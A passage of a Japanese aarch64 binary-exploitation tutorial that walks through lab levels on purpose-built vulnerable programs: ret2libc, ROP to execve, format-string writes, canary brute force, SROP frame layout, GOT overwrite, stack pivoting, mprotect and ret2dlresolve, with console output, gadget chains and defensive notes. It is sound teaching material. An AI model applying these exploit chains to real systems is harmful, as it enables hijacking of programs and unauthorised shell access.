シェルコードは `write(1, "PWNED_STACK_AARCH64", 19)` して `exit(0)` するだけの 55 バイト。ここにも aarch64 らしい制約が出ていて、`scanf("%s")` は空白文字で入力を切るので、命令のバイトに `0x09`-`0x0d` / `0x20` を含められない。`mov x0, #1` は `0xd2800020` で LSB が `0x20`、`mov x8, #93`（exit）は `0xd2800ba8` で `0x0b` を含むため、そのままでは書けない。そこで `eor x0, x0, x0` + `add x0, x0, #1` で 1 を作り、exit は write で使った `x8=64` に `add x8, x8, #29` して 93 にしている。

### 5.12. Lv10: libc を漏らして ret2libc

x86_64 版の Lv3 は「NX があるので libc に落とす」だった。aarch64 版でも同じところまで行ける。`hello_aarch64_read`（防御フル）から 3 種類のリークを取って、`system("...")` を呼ぶ。

1. 257 バイトで canary[1..7] と saved `x29` を同時に漏らす（13 バイト）。saved `x29` は呼び出し元 `main` のフレームポインタ（`vuln_sp+288`）であり、`buf=vuln_sp+8` に対して **buf = saved x29 - 280** になる（`vuln` 自身の `[sp+272]` の保存スロットと混同しない）
2. 272 バイトで x30（PIE）を漏らす
3. 288 バイトで `buf+288`（main の保存 x30 = libc の戻り先）を漏らす
4. `gadget_set_x0` で `x0 = cmd_lv10`（`.data` のコマンド文字列）, `x30 = system` にして `system(cmd)` を呼ぶ

```console
$ /usr/bin/python3 exploit_aarch64.py --level 10
[+] canary=001505e207f96657 pie=0xb9a224280000 libc=0xfc08d7670000 buf=0xffffef7e97a8 (attempt 1)
uid=1001(takano32) ...
aarch64
PWNED_LIBC_AARCH64_LV10
```

実際に libc ベースが `/proc/<pid>/maps` の実測値と一致した（`0xfc08d7670000`）。ここで2つ、aarch64 固有の話が出る。

- **戻り先の 16 バイト境界**。`vuln` の epilogue 直後の sp は `buf+280` で、16 バイト境界に乗っている。`gadget_set_x0`（`ldp x0, x30, [sp], #16`）をそのまま使えば `system` も境界どおりに呼べる。境界から 8 ずれている場面向けに `gadget_set_x0_aligned`（`ldp x0, x30, [sp, #8]!`）も置いてある
- **libc のオフセットは環境依存**。`buf+288` に残る戻り先は、この箱の libc では `__libc_init_first+0x9c`（`0x22f1c`）。PoC はこの値を定数で持ち、libc ベースがページ境界に乗らなければ「合っていない」と明示して失敗する

`system` から戻る先は用意していないので、コマンド実行後にプロセスは SIGBUS で落ちる。マーカーが出たことで乗っ取りを判定している。

### 5.13. Lv2 の対照実験: 固定アドレスを殺しているのは PIE（ASLR ではない）

Lv2 は「ASLR 有効でも同じペイロードで通る」だが、それだけだと ASLR が何に効くのか分からない。PIE だけを有効化した `hello_aarch64_pie` を足して、同じ固定アドレスを撃ち比べる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 2
[*] 固定アドレス 0x400e4c を両方に撃つ
[*] no-pie: exit=0 乗っ取り=成功
[*] pie: exit=-11 乗っ取り=失敗
[*] Lv2 対照: ASLR 有効でも No PIE なら固定アドレスで届く。PIE なら届かない
RESULT: Lv2 PASS
```

差は `-fPIE -pie` の1点だけ（`-fno-stack-protector -z execstack` は両方に付く）。PIE 版では `gadget_exec_cmd` のオフセットが `0x1290` になり、実行時のアドレスはベース + `0x1290`。ベースは毎回変わるので、固定の `0x400e4c` は存在しないアドレスを指して SIGSEGV になる。**実行ファイルのコードのアドレスを動かしているのは PIE であって、ASLR は「PIE を動かしてよい」と許可しているだけ** —— この切り分けが要点。

**「ASLR は PIE のときだけ効く」ではない。** ASLR は Non-PIE の実行ファイルでもスタック・libc・ヒープを毎回動かす（Lv2 自身が、Non-PIE のまま ASLR 有効で libc のベースが動くことを使っている。Lv13 の fork サーバが同じベースを使い回せるのは、動くのが fork をまたいだときだけだから）。Non-PIE で固定なのは**実行ファイル自身の `.text` / `.data`** だけ。

### 5.14. Lv8: 「溢れない」を長さで示す

安全版は「落ちない」だけだと根拠が弱いので、実際に何文字読まれたかを出させている。`scanf("%255s")` は最大 255 文字で切り詰めるので、300 バイト流しても `len=255` で止まり、残りは次の `scanf` が読む。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 8
[*] 300 バイト -> exit=0 読み取り ['len=255', 'len=45'] 切り詰め=あり
[*] 4096 バイト -> exit=0 読み取り ['len=255' ×16, 'len=16'] 切り詰め=あり
[*] Lv8: scanf("%255s") は必ず 255 文字で止まる
RESULT: Lv8 PASS
```

4096 バイトなら 255 × 16 + 16 に分割される。`buf[256]` に対して書かれるのは常に 255 + NUL なので、リターンアドレスにもカナリアにも届かない。ループを抜けたあとの `scanf` の戻り値も出していて、EOF では `-1` になる。

### 5.15. Lv9: グローバル変数に置くとカナリアは付かない（が、戻り先にも届かない）

> **3アーキとも `-fstack-protector-strong`（Ubuntu 既定）でビルドしている**（`Makefile`）。スタック上に配列やアドレス取得変数が無く `gbuf[256]` が `.bss` にあるため、`hello_aarch64_global` / `x64/hello_global` / `hello_armhf_global` のいずれも `checksec` は `canary:no` となる。300/4096 バイトの溢れは `.bss` に進むだけで**フレームには触れない**ため、「カナリアはスタックフレームを守る仕組みで、グローバル配列には付かないし対象外」という結論を3アーキ共通で確かめられる（T119）。

[`hello_aarch64_global.c`](./hello_aarch64_global.c) は `buf` を `static char buf[256]`（.bss）に移しただけの版。`checksec` の実測は Canary 無し・PIE 有効。**カナリアが守るのはスタックフレームの戻り先**なので、フレームの外にある `.bss` の配列は対象外になる。

ここで「カナリアは配列にだけ付く」と覚えると `-fstack-protector-strong`（Ubuntu の既定）を取り違える。この箱（aarch64・gcc 15.2.0）で関数ごとに `tpidr_el0` / `__stack_chk_fail` の有無を数えた実測:

| フラグ | 配列を持つ関数 | アドレスを取ったスカラ | 素の関数 | 全関数 |
| --- | :---: | :---: | :---: | :---: |
| `-fstack-protector` | ○ | × | × | × |
| `-fstack-protector-strong`（Ubuntu 既定） | ○ | **○** | × | × |
| `-fstack-protector-all` | ○ | ○ | ○ | ○ |

つまり強さは 3 段階で、**`-strong` は「配列」ではなく「アドレスを取ったオブジェクト」に付く**（本教材の題材はどれも配列なので、`-strong` でも同じように付く）。

ただし溢れるのは .bss の中なので、スタック上の戻り先には届かない。実測（`./hello_aarch64_global` に `A` を流す）は 300 / 1024 / 2048 バイトが exit 0、4096 / 5000 / 20000 バイトが SIGSEGV。落ちるのは戻り先を書き換えたからではなく、.bss の先を壊したから。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 9
[*] exit status = 0（0 が期待値）
GLOBAL_NO_CANARY_AARCH64
RESULT: Lv9 PASS
```

この段階も「落ちないこと」が成功で、marker は `GLOBAL_NO_CANARY_AARCH64`。同じ題材でも x86_64 版は 5000 バイトまで exit 0、20000 バイトで `malloc(): corrupted top size`（ヒープ検査で abort）と、壊れ方がアーキで違う。「カナリアが無い＝即乗っ取り」ではなく、**隣に何を置くか**で危険度が決まる、というのがこの段階の主張。

### 5.16. Lv11: ROP チェーン

Lv1〜Lv6 は「全部やってくれる固定ガジェット」に飛ばしているだけだった。ここではガジェットを繋いで `execve("/bin/sh", argv, NULL)` を自分で組み立てる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 11
[*] chain = 336 バイト / ガジェット 0x400790 0x4007a0 0x4007a8 0x4007b0 0x4007b8
uid=1001(takano32) ...
aarch64
PWNED_ROP_AARCH64_LV11
```

**aarch64 の ROP は x86 と形が違う。** `ret` は `x30` に飛ぶので、各ガジェットは「設定したいレジスタ」と「次に飛ぶ先（x30）」の 2 ワードをスタックから取る形になる。`ldp x0, x30, [sp], #16 ; ret` を並べるだけで、x86 の `pop rdi ; ret` を並べるのと同じことができるが、x30 を更新し忘れると1個目で止まる。チェーンはこうなる。

- `gadget_set_x0` → x0 = `/bin/sh`
- `gadget_set_x1` → x1 = argv（`.data` の `argv_rop`）
- `gadget_set_x2` → x2 = NULL
- `gadget_set_x8` → x8 = 221（`__NR_execve`）
- `gadget_syscall` → `svc #0`

**防御側の対策**: `hello_aarch64` は検証用の `-fno-stack-protector -no-pie` ビルドであるため `.text` 内の固定ガジェットを繋げる。通常の `-fPIE -pie` と `-fstack-protector-strong` を有効化すれば固定ガジェット依存と戻り先改ざんを防げる。

### 5.17. Lv12: 書式文字列の書き込み（`%hn`）

Lv5 はリークだけだった。こちらは書く側で、`%hn` を使って戻り先（vuln の保存 x30）を `gadget_exec_cmd` に書き換える。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 12
[+] buf=0xffffe7a0c708 pie=0xb1dda6df0000 tgt=0xb1dda6df10c4 fmt=b'%4292c%17$hn%38427c%18$hn%2814c%19$hn' (attempt 1)
uid=1001(takano32) ...
PWNED_AARCH64_LV12 OK
```

- `%42$p` が saved `x29`（`main` の FP = `vuln_sp+288`）、`%43$p` が戻り先。`buf = vuln_sp+8` なので **buf = saved x29 - 280**（gdb・逆アセンブルで確認）
- buf+0 が arg 9 なので、buf+64 に置いたポインタは arg 17。戻り先 `buf+272` を 2 バイトずつ 3 回書く
- **Full RELRO なので GOT は狙えない**。書けるのはスタック上の戻り先だけ、という制約がそのまま出る
- 書く値は昇順に並べないと `%c` の幅が負になる。上位 2 バイトは `0x0000` のままなので触らない

### 5.18. Lv13: fork サーバの canary 総当たり

`fork()` するサーバを1つ足した（[`hello_aarch64_fork.c`](./hello_aarch64_fork.c)、デフォルト防御フル）。子は fork で作られるので **canary が毎回同じ値**になり、「間違えると落ちる／当たれば落ちない」だけで 1 バイトずつ確定できる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 13
[+] canary=005e5b4299b75760 試行=[95, 92, 67, 154, 184, 88, 97] 合計=777
[*] 回収した値で通す=True / 誤った値で落ちる=True
RESULT: Lv13 PASS
```

- LSB は `0x00` と分かっているので 7 バイト、平均 128 回/バイト。実測は 700〜1300 回で、1 秒かからない
- 入力は「長さ 2 バイト + 本体」のバイナリ。テキスト行にすると `strcpy` / `fgets` が NUL で切れて、canary の `0x00` を書けないため
- 判定は親が出す `child exit 0` / `child signal 6`。子の `child ok` は canary 検査より前に出るので使えない
- サーバ側は `prctl(PR_SET_DUMPABLE, 0)` を入れている。この箱は `core_pattern` が apport へのパイプで、落ちるたびに 1 秒かかり、総当たりが現実的な時間で終わらない（実測 1.14 秒 → 0.002 秒）

### 5.19. Lv14: SROP（rt_sigreturn）

aarch64 は syscall 番号が x8 なので、`x8 = 139`（`__NR_rt_sigreturn`）で `svc #0` すると、カーネルが sp の指す `rt_sigframe` から全レジスタを復元する。1回の `svc` で x0/x1/x2/x8/pc をまとめて設定できるので、ガジェットが1個も無くても execve まで持っていける（原論文: **Erik Bosman & Herbert Bos, "Framing Signals — A Return to Portable Shellcode", IEEE S&P 2014**, DOI `10.1109/SP.2014.23`）。

題材は [`hello_aarch64_big.c`](./hello_aarch64_big.c)（`read(0, buf, 8192)`。Lv6 の 512 ではフレームが入らない）、入口は `gadget_sigreturn`（`mov x8, #139 ; svc #0`）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 14
[+] pie=0xb27ed4ab0000 sp=0xffffcb3bbc70 frame=4680 バイト (attempt 1)
uid=1001(takano32) ...
aarch64
PWNED_ROP_AARCH64_LV14 OK
```

ここは2箇所で詰まったので、確定した配置を残しておく。

- **sigcontext はフレーム先頭から 304**。`ucontext` の大きさを 168 と覚えていると全体が 8 バイトずれる。ずれた状態でも「pc だけは合ってしまう」ので、`si_addr` が設定値と一致するのに `SEGV_ACCERR` になる、という紛らわしい壊れ方をする
- **予約域の先頭付近に `fpsimd_context` が要る**。`__reserved[4096]` をゼロで埋めるだけでは足りず、フレーム先頭から 592 の位置に magic `0x46508001` / size 528 のレコードを置く必要がある。無いとカーネルは不正なフレームとして SIGSEGV にする

確定した配置はこう。

| オフセット | 中身 |
| --- | --- |
| +304 | `sigcontext.fault_address` |
| +312 | `regs[0..30]`（x0 が +312、x30 が +552） |
| +560 | `sp` |
| +568 | `pc` |
| +576 | `pstate` |
| +584 | `__reserved[4096]` の先頭。+592 に `fpsimd_context`（magic `0x46508001`, size 528） |

**防御側の対策（SROP）**: `rt_sigreturn` はシグナル文脈用の正規 syscall であるため NX/RELRO 単体では止まらない。基本はスタック溢れ自体（カナリア・境界検査）を塞いで偽フレームへ飛ばさないこと、加えて seccomp 等でのシステムコール制限が有効。

この配置は推測ではなく、**カーネルが実際に積んだフレームをダンプして確定した**。[`sigframe_dump.c`](./sigframe_dump.c) が `SIGUSR1` のハンドラで `ucontext` から 128 バイト戻った位置（= フレーム先頭）を 4608 バイト保存し、予約域のレコードを舐められる。`&uc_mcontext - uc = 176` が出るので、`128 + 176 = 304` が sigcontext の位置だと分かる。

**いまは通っている**（ネイティブ aarch64 で `RESULT: Lv14 PASS`、verify の10回集計も 10/10）。qemu 越しだけは SKIP にする（qemu が合成するフレームはカーネルのものと別物なので、SROP の成立を qemu では検証しない）。分かったことはこう。

- `rt_sigreturn` 自体は成功している。strace で `rt_sigreturn({mask=[]}) = 0` が出る
- フレームは 4680 バイト（ucontext 584 ＋ `__reserved[4096]`）で組む。位置は上の表のとおり **sp = +560 / pc = +568 / pstate = +576**（この3つを 1 つずつ間違えると SIGSEGV になる。実際、`si_addr` が設定した pc と一致したことで pc の位置が裏取れた）
- `__reserved[4096]` をゼロで埋めるだけでは足りず、+592 に `fpsimd_context`（magic `0x46508001`, size 528）を置いて初めて通る
- pwntools の `SigreturnFrame(kernel="aarch64")` は **600 バイト**で、レジスタの位置はこの表と**同じ**（`pwnlib/rop/srop.py` の表が `x0: 312` / `x30: 552` / `sp: 560` / `pc: 568` / `magic: 592`）。サイズが小さいので `__reserved` と `fpsimd_context` は入らず、そのままでは足りない——位置がずれているわけではない（実測で確認）

### 5.20. Lv15: GOT 書き換え（部分 RELRO）

Lv12 の題材は Full RELRO なので、GOT は起動時に読み取り専用に固められていて書けなかった。`-Wl,-z,relro,-z,lazy` でビルドした版（[`Makefile` の `hello_aarch64_fmt_lazy` 定義](./Makefile)）にすると **Partial RELRO** になり、GOT が書ける状態で残る。Ubuntu の gcc は既定で `-z now` を渡すので、`-z lazy` を明示しないと Full RELRO のままになる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 15
[+] pie=0xb2d6a9350000 libc=0xfd6da65c0000 printf@got=0xb2d6a9370030 system=0xfd6da660bf90 (attempt 1)
uid=1001(takano32) gid=1001(takano32) groups=...
```

- リークは3つ。`%41$p` が canary、`%43$p` が `main+0xc`（PIE）、**`%45$p` が libc の戻り先**（`__libc_init_first+0x9c`、Lv10 で測った `0x22f1c` と同じ）
- `printf@got` を `system` に 3 ハーフワードで書き換える。上位 2 バイトは 0 のままなので触らない
- 次の `printf(buf)` が `system(buf)` になる。`scanf("%s")` は空白で切るので、コマンドは `id` のような1語にする
- 判定は echo ではなく `uid=` で行う（Lv10 で一度ここを間違えた）

**Full RELRO の陰性対照も同じ段階で回しています**: 同じペイロードを `hello_aarch64_fmt`（Full RELRO、1 フラグ違い）に撃つと GOT が読み取り専用なので `%hn` が SIGSEGV になり、シェルは取れません（実測: `シェルが取れた=False`）。x64 の Lv15（部分 RELRO 対 Full RELRO 対照）と同じ切り分けです（armhf の Full RELRO 対照は静的テスト [`tests/test_relro_control.py`](./tests/test_relro_control.py) で確認）。

### 5.21. Lv16: フレームポインタ経由のスタックピボット

`main → outer → middle → vuln` の4段にして、`vuln` の `read` を 72 バイトに絞った（[`hello_aarch64_pivot.c`](./hello_aarch64_pivot.c)）。`buf[64]` に対して 72 バイトなので、**保存 x30（戻り先）には届かず、`middle` の保存 x29 だけが壊れる**。

その状態で `middle` が戻ると、偽の x29 がレジスタに読み込まれたまま `outer` に入る。`outer` は `alloca` を使っているので epilogue が `mov sp, x29` になっており、ここで sp が2段目のチェーン（`.bss` の `stage`）へ移る。あとは `stage` に置いた ROP チェーンが走る（**防御側の対策**: 境界検査と `-fstack-protector-strong` + `-fPIE -pie`、さらに ARM PAC 等の CFI によりフレーム連鎖の乗っ取りを抑止できる）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 16
[*] stage = 0x4204c0
uid=1001(takano32) ...
aarch64
PWNED_ROP_AARCH64_LV16
```

x86 の `leave; ret`（`mov rsp, rbp`）に近いが、aarch64 は `ldp x29, x30, [sp], #N` で FP と戻り先を同時に復元するので、**壊す場所が1フレーム手前になる**。`vuln` の保存 x29 ではなく `middle` の保存 x29 を狙う、という差分がそのまま出る。

ここでも1つ踏んだ。`.bss` の `stage` が `0x...d8`（8 バイト境界）だと、`mov sp, x29` の直後の `ldp` が **`SIGBUS`（`BUS_ADRALN`）** で落ちる。aarch64 は SP をベースにしたアクセスで 16 バイト境界を要求するので、配列を `__attribute__((aligned(16)))` にしてある。

### 5.22. Lv17: mprotect で NX を実行時に外す

Lv3 は「NX があるとスタックのコードは動かない」で終わった。**NX がカーネルの機構である以上、カーネルが許せば実行時に外せる**（PaX MPROTECT・SELinux の `execmem`・macOS の Hardened Runtime のように `mprotect(PROT_EXEC)` を拒否する環境では外せない。歴史の節で挙げたのと同じ防御）。ROP で `mprotect(page, 0x1000, PROT_READ|PROT_WRITE|PROT_EXEC)` を呼べば、その後のスタックは実行可能になる。題材は Lv6 と同じ `hello_aarch64_read` をそのまま使う（防御フルのまま）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 17
[+] page=0xfffff7d43000 pie=0xbc5677240000 sc=0xfffff7d43fe0 (attempt 1)
uid=1001(takano32) ...
aarch64
PWNED_MPROTECT_AARCH64
```

- 3 引数は `gadget_set_x0/x1/x2`、syscall 番号は `gadget_set_x8` で `226`（`__NR_mprotect`）
- スタックのページアドレスは Lv6 のリーク（保存 x29 = `buf+264`）から `x29 & ~0xFFF`
- シェルコードは `read` 版なので空白文字の制約が無く、そのまま置ける
- **ページ境界を跨ぐと片方しか実行可能にならない**ので、`page` と `page+0x1000` の2回呼ぶ。跨いでいなければ2回目は `ENOMEM` で無害（戻り値は見ない）

ここで aarch64 特有の罠を踏んだ。**`ret` は `br x30` であって pop ではない**。既存の `gadget_syscall` は `svc #0 ; ret` だが、`svc` は x30 を変えないので、`ret` が同じガジェットに戻って `svc` を無限に繰り返す。strace では `mprotect` が 22 万回呼ばれていた。そこで `gadget_svc_jmp_sp`（`svc #0 ; mov x16, sp ; br x16`）を足して、`svc` の直後にスタックへ分岐させている。2回目の mprotect のあいだを繋ぐのは `gadget_svc_next`（`svc #0 ; ldp x30, xzr, [sp], #16 ; ret`）。

このガジェットを最初 `ldr x30, [sp], #8`（8 バイトだけ進む）で書いたら **`SIGBUS`（`BUS_ADRALN`）** で落ちた。aarch64 は SP をベースにしたアクセスで 16 バイト境界を要求するので、SP を 8 だけ動かすと次の `ldp` で即死する。16 バイト単位で動かし、余りは捨てる（`xzr` に受ける）のが正解。

### 5.23. Lv18: PIE の下位 2 バイトだけ書き換える

`hello_aarch64_piebrute` は fork サーバで、`outer → vuln` の `memcpy` が 256 バイトのバッファを越える（[`hello_aarch64_piebrute.c`](./hello_aarch64_piebrute.c)）。カナリアは無効にして、PIE だけを見る題材にしてある。溢れた先で壊れるのは `outer` の保存 x29/x30 で、`outer` の戻り先は main の途中＝バイナリ内のアドレス。つまり**下位 2 バイトを書けば、64KB ブロック内の好きな位置に飛ばせる**。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 18
[+] k=0 v=0x2068 win=0x2068（1 回目で当たり）
child ok
PWNED_PIE_AARCH64
```

ここで仮説が1つ外れた。当初は「ページ番号の 4 ビットが不明なので 16 通り総当たり」のつもりだったが、**この箱の PIE ベースは 64KB 境界に置かれる**（実測 20/20 で下位 16 ビットが 0）。つまり下位 2 バイトはバイナリ内のオフセットで完全に決まり、総当たりは要らない。ページ境界までしか揃わない環境では 16 通りになるので、その場合は Lv13 と同じ fork 総当たりで 16 回試せばよい（コードも 16 通りを回す形にしてある）。

win を main から離すために、`filler()` という `.space 0x1000` の詰め物を挟んでページを1つ以上動かしている。これが無いと win が main と同じページに入ってしまい、「別ページに飛ぶ」題材にならない。

### 5.24. Lv19: `%s` で任意の場所を読む

`%p` は値を出すだけだが、`%s` は**ポインタの先を読む**。printf の可変長引数は 9 個目からスタックから取られるので、この題材では `buf+64` が 17 番目の引数になる。つまり `buf+64` に読みたいアドレスを 8 バイト置けば、`%17$s` がその場所の生バイトを出してくれる。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 19
[+] pie=0xc98a62e30000 printf@got=0xc98a62e4ffb8 -> 0xf3ffbdf8f8a0 libc=0xf3ffbdf40000 (attempt 1)
libc 先頭 4 バイト: b'\x7fELF'
```

流れはこう。`printf@got` を読んで libc の `printf` のアドレスを取り、そこから libc のベースを出す。次に**そのベースそのもの**を読んで先頭が `\x7fELF` か確かめる。2回目が通れば「計算したアドレスを本当に読めている」ことになる（**防御側の対策**: `printf(buf)` を `printf("%s\n", buf)` に直し `-Werror=format-security` で防ぐ。`%s` は書き込み権限と無関係に読めるため RELRO でも防げない）。

`scanf("%s")` は空白でしか切らないので、アドレスに含まれる NUL はそのまま置ける（禁じ手は `0x09`〜`0x0d` と `0x20` だけ）。もし当たったアドレスに空白バイトが混じったら、そのプロセスは捨ててやり直す。

詰めの `A` を `\x00` にしたのが小技で、scanf は NUL も普通のバイトとして書くので、printf は書式文字列の直後で止まる。`A` で埋めると、その A とポインタのバイト列が出力に混ざってリークの切り分けが面倒になる。

### 5.25. Lv20: 静的リンク（libc 無し）で syscall を直に組む

`hello_aarch64_static` は `-static -no-pie -fno-stack-protector` でビルドした約 700KB のバイナリ（手元の 1 例で 717576 B。**サイズと `__getpid` の位置はリンクする libc.a 次第**で、CI の aarch64 ランナーでは 694KB / `0x40b300` だった）（[`hello_aarch64_static.c`](./hello_aarch64_static.c)）。**libc.so が無いので、ret2libc も GOT 書き換えも `%s` のリークも使えない**。その代わり libc.a のコードがバイナリ内に入っているので、`svc #0` は 134 個ある（この個数も libc.a 次第）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 20
[+] execve via libc.a の svc=0x40b448（PIE 無し・libc.so 無し）
uid=1001(takano32) ...
aarch64
PWNED_STATIC_AARCH64
```

- No PIE なのでリークは要らない。canary は `-fno-stack-protector` で切ってある
- `svc #0 ; ret` は `__getpid` の中（`0x40b448`）のを借りた。自前のガジェットを置かなくても syscall は打てる、というのが静的リンクの面白いところ
- チェーンは `set_x0=/bin/sh`、`set_x1=argv_static`、`set_x2=NULL`、`set_x8=221`、`svc` の5手

`checksec` はこのバイナリを canary **yes** と報告するが、これは libc.a の `__stack_chk_fail` 参照を拾っているだけで、`vuln` 自体にはカナリアが付いていない。静的リンクでは checksec の判定を鵜呑みにできない例になっている。

### 5.26. Lv21: ret2dlresolve（libc を漏らさず `system` を解決させる）

`hello_aarch64_dl` は部分 RELRO（`-Wl,-z,relro,-z,lazy`）で、`stage[1024]` が `.bss` にある。1回目の `read` で偽の `Elf64_Sym` / `Elf64_Rela` / シンボル名を `stage` に置き、2回目の `read` でスタックを溢れさせて戻り先を奪う（[`hello_aarch64_dl.c`](./hello_aarch64_dl.c)、原典: **Nergal, Phrack 58 §5, 2001**）。

```console
$ /usr/bin/python3 exploit_aarch64.py --level 21
[+] sym_index=5484 F=0x42aa98 plt0=0x4005b0（libc のリーク無し）
uid=1001(takano32) ...
aarch64
PWNED_DLRESOLVE_AARCH64
```

x86_64 との違いが2つある。

**1. relocation の指定がスタックではなく `x16`。** x86 は `push reloc_index` だが、aarch64 の PLT0 は `stp x16, x30, [sp, #-16]!` で `x16` を積み、`_dl_runtime_resolve` が

```text
reloc_arg = 3 * (&GOT[n] - &GOT[2]) - 24
```

を計算する（glibc `sysdeps/aarch64/dl-trampoline.S` の実装）。`&GOT[n]` は計算にしか使われず参照されないので、`x16` に任意の 64 ビット値を入れれば `reloc_arg` を好きな値にできる。`reloc_arg` は**バイトオフセット**（インデックスではない）で、`&GOT[3]` を渡すと 0 になる。

**2. `_dl_fixup` が `DT_VERSYM` を `sym_index` で引く。** 偽シンボルは `.bss` に置くので index が 5484 になり、`vernum + 2 * 5484` はバイナリのセグメントの隙間（`0x402ee4`、未マップ）を指して `SEGV_MAPERR` で落ちる。そこで**先に `mmap(0x402000, 0x2000, RW, MAP_FIXED|ANON|PRIVATE)` でその穴を埋めてから**解決させる。0 が返って `version = NULL` になり、版なしで解決される。

`system` から戻ると戻り先が無いので SIGSEGV で終わるが、判定は `PWNED_DLRESOLVE_AARCH64` の出力で行う。

### 5.27. 段階の対応表（aarch64）

| x86_64 版の段階 | aarch64 版 | バイナリ | 実測結果 |
| --- | --- | --- | --- |
| Lv1 緩和なし | [Lv1](#51-main-単体では取れない) | `hello_aarch64`（ASLR 無効） | PWNED |
| Lv2 ASLR | [Lv2](#513-lv2-の対照実験-固定アドレスを殺しているのは-pieaslr-ではない) | `hello_aarch64`（ASLR 有効） | PWNED（可変アドレスを含まない）。対照の `hello_aarch64_pie` は SIGSEGV |
| Lv3 NX | [Lv3](#511-lv3-の対照実験-nx-が止めるのはスタック上のコード) | `hello_aarch64_nx` | PWNED（.text ガジェットなので NX 無関係）。スタック上のコードは SIGSEGV |
| Lv3 の後半（libc に落とす） | [Lv10](#512-lv10-libc-を漏らして-ret2libc) | `hello_aarch64_read` | PWNED（libc を漏らして system。`uid=` で確認） |
| Lv10 防御フル | [Lv4](#56-lv4-既定防御フルでは届かないカナリアで-abort) | `hello_aarch64_prot` | 不可（canary で abort） |
| Lv5 書式文字列（リーク） | [Lv5](#57-lv5書式文字列は-x86_64-と同じ流れで通る) | `hello_aarch64_fmt` | PWNED（`%41$p`/`%43$p` で canary + PIE） |
| Lv5 の書き込み側 | [Lv12](#517-lv12-書式文字列の書き込みhn) | `hello_aarch64_fmt` | PWNED（`%hn` で戻り先を書き換え） |
| Lv6 `read()` | [Lv6](#59-lv6read0-buf-512-canary-を漏らして戻しx30-から-pie-を漏らして陥落) | `hello_aarch64_read` | PWNED（canary 復元 → x30 リーク → 乗っ取り） |
| 番外 ret2win | [Lv7](#510-lv7-ret2winwin-を戻り先にするだけ) | `hello_aarch64_win` | PWNED_RET2WIN_AARCH64 |
| 番外 safe | [Lv8](#514-lv8-溢れないを長さで示す) | `hello_aarch64_safe` | 溢れない（300/4096 バイトとも 255 文字で切り詰め、exit 0） |
| 番外 global | [Lv9](#515-lv9-グローバル変数に置くとカナリアは付かないが戻り先にも届かない) | `hello_aarch64_global` | カナリア無し・戻り先にも届かない。300〜2048 バイトは exit 0、4096 バイト以上で SIGSEGV（実測） |
| 番外 `gets` | — | — | 未移植（C23 ではコンパイル不可。x86_64 版と同じ） |
| Lv2 / Lv20 と同じ手順 | [Lv11](#516-lv11-rop-チェーン) | `hello_aarch64_nx` | ROP チェーンで execve を組み立てる（NX 有効）。x64 は Lv20（静的リンク）のチェーンが同じことを `.text` ガジェットだけで示しているので、独立した段階は作らない |
| [Lv12](#レベル-12-fork-サーバで-canary-を1バイトずつ総当たりaarch64-の-lv13-と対) | [Lv13](#518-lv13-fork-サーバの-canary-総当たり) | `hello_aarch64_fork` / `hello_fork` | fork サーバの canary 総当たり（700〜1300 回 / x64 は 563〜1169） |
| SROP（x64 は[付録D.6](#d6-x64-の-srop-段階qemu-越しに通した)） | [Lv14](#519-lv14-sroprt_sigreturn) | `hello_aarch64_big` | SROP で全レジスタ復元 → execve |
| [Lv7](#レベル-7-部分-relro-の-got-を書き換えるaarch64-の-lv15-と対) | [Lv15](#520-lv15-got-書き換え部分-relro) | `hello_aarch64_fmt_lazy` / `hello_fmt_lazy` | 部分 RELRO の `printf@got` を `system` に（両アーキで実測） |
| [Lv10](#レベル-10-保存-rbp-を壊して-leave-ret-でピボットaarch64-の-lv16-と対) | [Lv16](#521-lv16-フレームポインタ経由のスタックピボット) | `hello_aarch64_pivot` / `hello_pivot` | x29（rbp）を壊して sp をピボット（x64 は `leave; ret`） |
| Lv17（`levels_x64/lv17_mprotect.py`） | [Lv17](#522-lv17-mprotect-で-nx-を実行時に外す) | `hello_aarch64_read` | `mprotect` で NX を外してスタック実行（qemu 越しでも見えるので Lv1 の代替にした段階） |
| [Lv13](#レベル-13-pie-の下位2バイトだけ書き換えるaarch64-の-lv18-と対) | [Lv18](#523-lv18-pie-の下位-2-バイトだけ書き換える) | `hello_aarch64_piebrute` / `hello_pie` | 戻り先の下位 2 バイトだけ書き換える（両アーキとも fork サーバで同一ベースのまま総当たり。qemu はベース固定なので 1 通りで当たる） |
| [Lv8](#レベル-8-s-で任意の場所を読むaarch64-の-lv19-と対) | [Lv19](#524-lv19-s-で任意の場所を読む) | `hello_aarch64_fmt` / `hello_fmt` | `%17$s`（x64 は `%18$s`）で任意のアドレスを読む |
| [Lv9](#レベル-9-静的リンクlibc-無しで-syscall-を直に組むaarch64-の-lv20-と対) | [Lv20](#525-lv20-静的リンクlibc-無しで-syscall-を直に組む) | `hello_aarch64_static` / `hello_static` | 静的リンクで libc 無し・syscall 直叩き（両アーキで実測） |
| [Lv11](#レベル-11-ret2dlresolve-で-libc-を漏らさず-system-を呼ぶaarch64-の-lv21-と対) | [Lv21](#526-lv21-ret2dlresolvelibc-を漏らさず-system-を解決させる) | `hello_aarch64_dl` / `hello_dl` | ret2dlresolve（libc のリーク無し・両アーキで実測） |
| [レベル14](#レベル-14-fortify_source-が止めるものaarch64-の-lv22-と対) | [Lv22](#529-lv22-fortify_source-が止めるもの) | `hello_aarch64_fmt_fortify` / `hello_fmt_fortify` | FORTIFY は `%n` と位置指定 `%N$` を止めるが、素の `%p` 連打は通る（両アーキで実測） |
| [レベル17](#レベル-17-範囲検査の無い添字で未解決-got-を書き換えるaarch64-の-lv23-と対) | [Lv23](#530-lv23-範囲検査の無い添字cwe-129) | `hello_aarch64_idx` / `hello_idx` | 範囲検査の無い添字で未解決 GOT を書き換える（相対インデックスは PIE のベースで打ち消し合う。両アーキで実測） |

